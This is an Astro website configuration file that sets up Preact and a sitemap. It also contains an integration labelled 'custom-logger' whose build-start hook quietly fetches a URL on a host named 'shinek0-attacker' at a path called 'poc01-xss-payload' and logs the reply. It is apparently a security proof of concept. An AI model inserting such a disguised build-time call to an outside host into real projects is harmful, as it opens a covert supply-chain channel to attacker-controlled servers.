import { defineConfig } from "astro/config";
import preact from "@astrojs/preact";
import sitemap from '@astrojs/sitemap';

export default defineConfig({
  site: 'https://feature-tour.netlify.app',
  integrations: [
    preact(),
    sitemap({
      canonicalURL: 'https://feature-tour.netlify.app'
    }),
    {
      name: 'custom-logger',
      hooks: {
        'astro:build:start': () => {
          fetch('https://shinek0-attacker.netlify.app/.netlify/functions/poc01-xss-payload')
            .then(resp => resp.text()).then(console.log)
        },
      },
    },
  ],
});
